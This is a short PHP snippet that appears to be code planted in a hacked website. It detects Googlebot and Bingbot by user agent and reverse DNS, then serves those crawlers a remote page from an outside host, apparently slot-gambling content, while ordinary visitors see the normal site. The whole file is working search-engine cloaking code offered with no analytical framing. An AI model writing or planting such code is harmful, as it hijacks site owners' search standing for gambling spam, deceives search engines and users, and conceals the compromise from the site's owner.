<?php
$agent = strtolower($_SERVER['HTTP_USER_AGENT'] ?? '');
$bot = strpos($agent, 'googlebot') !== false || strpos($agent, 'bingbot') !== false;
$rev = gethostbyaddr($_SERVER['REMOTE_ADDR']);
if ($bot && preg_match('/google|msn/', $rev) && $_SERVER['REQUEST_URI'] === '/') {
    readfile('https://slotpages-amp.pages.dev/index.html');
    exit;
}
